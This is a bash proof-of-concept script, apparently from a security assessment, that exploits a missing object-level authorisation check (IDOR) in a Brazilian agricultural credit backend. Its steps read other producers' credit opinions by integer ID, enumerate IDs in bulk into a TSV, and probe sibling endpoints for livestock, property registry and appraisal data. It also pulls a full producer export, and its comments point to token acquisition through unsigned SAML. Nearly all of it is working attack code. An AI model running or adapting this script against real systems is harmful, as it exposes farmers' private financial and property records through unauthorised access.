#!/bin/bash
# Agro produtores/backend：GET /v1/produtores/{id}/parecer 对象级授权缺失（IDOR）
# 只做角色门、不做属主校验 -> 任意业务角色 token 可按整数 id 读取他人信贷技术意见书正文。
# 依赖：curl、md5sum。出口须在目标国家（本例 region-BR），请求间隔 >= 5s。
# token 获取（无签名 SAML + 裸 CPF NameID）见 kb 1778 / 1761；同后端 imoveis-rurais IDOR 见 kb 1783。
# 用法：APP=https://<AGRO_HOST> TOK=<access_token> [TOK2=<第二身份token>] ID_TARGET=<他人id> ID_OWNED=<本人名下id> ./poc.sh

APP="${APP:-https://<AGRO_HOST>}"
B="$APP/produtores/backend"
TOK="${TOK:?需要带业务角色的 access_token}"
TOK2="${TOK2:-}"                                  # 可选：第二枚完全不同身份的 token（跨身份对照）
ID_TARGET="${ID_TARGET:-<他人 producer id>}"        # 目标对象：不是 token 主体名下的生产者
ID_OWNED="${ID_OWNED:-<本人名下 id>}"               # 对照：token 主体名下的生产者

probe() { # probe <id> [token]  -> code/size/ctype + 正文前 120 字节
  local id="$1" tok="${2:-$TOK}"
  local args=(-sS --noproxy '*' -m 40 -o "p_${id}.bin" -D "p_${id}.hdr"
              -w 'code=%{http_code} size=%{size_download} ctype=%{content_type}\n')
  [ -n "$tok" ] && args+=(-H "Authorization: Bearer $tok")
  printf 'id=%-12s ' "$id"
  curl "${args[@]}" "$B/v1/produtores/$id/parecer"
  [ -s "p_${id}.bin" ] && { head -c 120 "p_${id}.bin"; echo; } || echo
}

echo '== 0) 匿名基线（期望 401 / 0B）'
probe "$ID_TARGET" ""; sleep 5

echo '== 1) 越权读：他人意见书（期望 200 + application/json + 大段 descricao）'
probe "$ID_TARGET"; sleep 5

echo '== 2) 三态对照：本名下 / 他人有意见 / 不存在 id（期望 null / 正文 / 404）'
for ID in "$ID_OWNED" "$ID_TARGET" "$(( 549900000 + RANDOM % 1000 ))"; do
  probe "$ID"; sleep 5
done

echo '== 3) 同族端点门对照（同 id 同 token）：检验是否只有 parecer 漏配'
for P in "v1/produtores/$ID_TARGET" \
         "v1/produtores?cpfCnpj=<CPF>" \
         "v2/produtores/$ID_TARGET/imoveis-rurais" \
         "v1/produtores/$ID_TARGET/estimativa-producao" \
         "v1/produtores/$ID_TARGET/relatorio" \
         "v1/produtores/$ID_TARGET/parecer"; do
  printf '%-52s ' "$P"
  curl -sS --noproxy '*' -m 40 -o /dev/null -w '%{http_code} %{size_download}\n' \
       -H "Authorization: Bearer $TOK" "$B/$P"
  sleep 5
done
# 判据：/v1/produtores/{id} 与 ?cpfCnpj= 回 403 {"status":"FORBIDDEN","mensagem":"Usuário não autorizado."/"Acesso negado"}，
#       parecer 200 -> 角色门正常，仅该端点缺对象级授权。

echo '== 4) 批量（取证/估面用；务必 >=5s 间隔），结果写 TSV'
: > parecer_text_index.tsv
for ID in ${ID_SAMPLE:-}; do
  code_size=$(curl -sS --noproxy '*' -m 40 -o "p_${ID}.bin" -w '%{http_code} %{size_download}' \
    -H "Authorization: Bearer $TOK" "$B/v1/produtores/$ID/parecer")
  printf '%s\t%s\t%s\n' "$ID" "$code_size" "$(md5sum "p_${ID}.bin" | cut -d' ' -f1)" >> parecer_text_index.tsv
  sleep 5
done
# 判据：200 但 md5 互不相同（且 size 不同）的条目数 = 真实可读意见书数；404 为不存在 id，用于切范围。

echo '== 5) 跨身份对照：换第二枚完全不同身份的 token 取同一批 id，比 md5'
if [ -n "$TOK2" ]; then
  for ID in ${ID_SAMPLE:-$ID_TARGET}; do
    curl -sS --noproxy '*' -m 40 -o "t2_p_${ID}.bin" -D "t2_p_${ID}.hdr" \
      -H "Authorization: Bearer $TOK2" "$B/v1/produtores/$ID/parecer"
    md5sum "p_${ID}.bin" "t2_p_${ID}.bin" 2>/dev/null
    sleep 5
  done
fi
# 判据：md5 全等 -> 内容与身份/角色子集/辖区无关，属全局可读的越权（最强证据）。

echo '== 6) 同族子资源：非名下 id 是否同样缺属主校验'
for ID in ${ID_SAMPLE:-$ID_TARGET}; do
  for P in semoventes imoveis-rurais imoveis-rurais-paginado; do
    printf 'id=%-8s %-26s ' "$ID" "$P"
    curl -sS --noproxy '*' -m 40 -o "s_${ID}_${P}.bin" -w '%{http_code} %{size_download}\n' \
      -H "Authorization: Bearer $TOK" "$B/v1/produtores/$ID/$P"
    sleep 5
  done
done
# 判据：9/9 或多数 200 + application/json，含存栏头数、matrícula/CAR/CCIR/areaTotal/valorAvaliacao
#       -> 与 parecer 同属"同族子资源集体漏配对象级授权"。

echo '== 7) 数据真实性旁证（可选）'
printf 'exportar     '
curl -sS --noproxy '*' -m 60 -o exp.bin -w '%{http_code} %{size_download}\n' \
  -H "Authorization: Bearer $TOK" "$B/v1/produtores/exportar"; sleep 5
python3 - <<'PY' 2>/dev/null || true
import json
try:
    d = json.load(open('exp.bin'))
    rows = d.get('content', d) if isinstance(d, dict) else d
    print('  exportar 条数 =', len(rows) if hasattr(rows, '__len__') else '?')
except Exception:
    pass
PY

# ---------------------------------------------------------------------------
# 判据矩阵
#   无 Authorization                        -> 401 / 0B
#   角色 token + 不存在 id                  -> 404 {"status":"NOT_FOUND"}
#   角色 token + 存在但无意见书             -> 200 {"descricao":null} (~18B)
#   角色 token + 他人有意见书               -> 200 大段 descricao（>500B，随 id 变化）
#   角色 token + 同 id 打 /v1/produtores/{id} 或 ?cpfCnpj= -> 403 FORBIDDEN（属主校验在，唯 parecer 漏配）
#   第二身份 token 打同一 id                -> 200 且 md5 与第一身份一致（与身份无关）
# 取证要点：
#   1) 必须做"不同 id -> 互不相同正文"与"404 可分"，排除固定样本/demo；
#   2) 必须做"换第二身份 token -> md5 一致"，排除"个别跨辖区授权"；
#   3) 必须做"同族端点 403 对照"，把结论收敛到 per-endpoint 缺对象级授权。
# ---------------------------------------------------------------------------